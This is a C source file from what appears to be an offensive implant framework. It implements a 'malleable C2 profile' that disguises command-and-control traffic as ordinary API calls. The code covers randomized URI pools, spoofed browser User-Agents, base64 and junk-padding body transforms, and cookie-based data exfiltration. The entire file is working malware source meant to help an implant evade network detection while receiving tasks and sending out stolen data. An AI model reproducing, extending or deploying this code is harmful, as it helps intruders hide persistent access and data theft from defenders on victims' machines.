#include "../../include/prism.h"

// Malleable C2 Profile
//
// Allows the operator to customize the HTTP traffic pattern at build time.
// Instead of hardcoded URIs and headers, the implant uses a profile struct
// that controls: HTTP method, URI paths, headers, query params, body
// transforms (base64, prepend/append junk), and cookie-based data exfil.

// Default profile — mimics a generic API client
C2_PROFILE g_default_profile = {
    .get_verb   = L"GET",
    .post_verb  = L"POST",

    // URIs (randomized per-request from pool)
    .uri_checkin   = { L"/api/v2/health", L"/api/v2/status", L"/api/v2/ping", NULL },
    .uri_task      = { L"/api/v2/sync",   L"/api/v2/pull",   L"/api/v2/check", NULL },
    .uri_result    = { L"/api/v2/push",   L"/api/v2/upload", L"/api/v2/data", NULL },
    .uri_module    = { L"/api/v2/assets", L"/api/v2/fetch",  L"/api/v2/pkg", NULL },

    // Extra headers
    .headers = L"Accept: application/json\r\n"
               L"Cache-Control: no-cache\r\n"
               L"X-Request-ID: %AGENT_ID%\r\n",

    // User-Agent pool
    .user_agents = {
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Edg/120.0.0.0",
        NULL
    },

    // Body transforms
    .body_transform = TRANSFORM_NONE,
    .body_prepend   = "",
    .body_append    = "",

    // Data in cookies (alternative to body for GET requests)
    .use_cookie_data = FALSE,
    .cookie_name     = "session",
};

// Pick a random URI from a pool
LPCWSTR profile_pick_uri(LPCWSTR* pool) {
    int count = 0;
    while (pool[count]) count++;
    if (count == 0) return L"/";

    BYTE rand_byte;
    crypto_rand_bytes(&rand_byte, 1);
    return pool[rand_byte % count];
}

// Pick a random User-Agent
LPCWSTR profile_pick_ua(C2_PROFILE* p) {
    return profile_pick_uri(p->user_agents);
}

// Apply body transform for sending
BOOL profile_transform_send(C2_PROFILE* p, PBYTE data, DWORD data_len,
                            PBYTE* out, DWORD* out_len) {
    DWORD prepend_len = (DWORD)strlen(p->body_prepend);
    DWORD append_len = (DWORD)strlen(p->body_append);

    switch (p->body_transform) {
    case TRANSFORM_BASE64: {
        DWORD b64_len = 0;
        CryptBinaryToStringA(data, data_len, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                             NULL, &b64_len);

        // Overflow-checked total — without this a large prepend/append could
        // wrap a DWORD and we'd HeapAlloc a tiny buffer then memcpy the
        // unwrapped length into it.
        SIZE_T total_sz = (SIZE_T)prepend_len + (SIZE_T)b64_len + (SIZE_T)append_len;
        if (total_sz > MAX_TASK_DATA) return FALSE;

        PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (DWORD)total_sz + 1);
        if (!buf) return FALSE;

        memcpy(buf, p->body_prepend, prepend_len);
        CryptBinaryToStringA(data, data_len, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                             (char*)buf + prepend_len, &b64_len);
        memcpy(buf + prepend_len + b64_len, p->body_append, append_len);
        *out = buf;
        *out_len = (DWORD)total_sz;
        return TRUE;
    }

    case TRANSFORM_NONE:
    default: {
        SIZE_T total_sz = (SIZE_T)prepend_len + (SIZE_T)data_len + (SIZE_T)append_len;
        if (total_sz > MAX_TASK_DATA) return FALSE;

        PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (DWORD)total_sz);
        if (!buf) return FALSE;

        memcpy(buf, p->body_prepend, prepend_len);
        memcpy(buf + prepend_len, data, data_len);
        memcpy(buf + prepend_len + data_len, p->body_append, append_len);
        *out = buf;
        *out_len = (DWORD)total_sz;
        return TRUE;
    }
    }
}

// Strip body transform on receive
BOOL profile_transform_recv(C2_PROFILE* p, PBYTE data, DWORD data_len,
                            PBYTE* out, DWORD* out_len) {
    DWORD prepend_len = (DWORD)strlen(p->body_prepend);
    DWORD append_len = (DWORD)strlen(p->body_append);

    // Overflow-safe guard: compare in SIZE_T so prepend_len + append_len can't
    // wrap to a small value and bypass the bounds check.
    SIZE_T framing = (SIZE_T)prepend_len + (SIZE_T)append_len;
    if ((SIZE_T)data_len < framing) return FALSE;

    DWORD payload_len = data_len - prepend_len - append_len;
    PBYTE payload = data + prepend_len;

    switch (p->body_transform) {
    case TRANSFORM_BASE64: {
        PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, payload_len);
        if (!buf) return FALSE;

        DWORD decoded_len = payload_len;
        if (!CryptStringToBinaryA((char*)payload, payload_len,
                                  CRYPT_STRING_BASE64, buf, &decoded_len, NULL, NULL)) {
            HeapFree(GetProcessHeap(), 0, buf);
            return FALSE;
        }
        *out = buf;
        *out_len = decoded_len;
        return TRUE;
    }

    case TRANSFORM_NONE:
    default: {
        PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, payload_len);
        if (!buf) return FALSE;
        memcpy(buf, payload, payload_len);
        *out = buf;
        *out_len = payload_len;
        return TRUE;
    }
    }
}
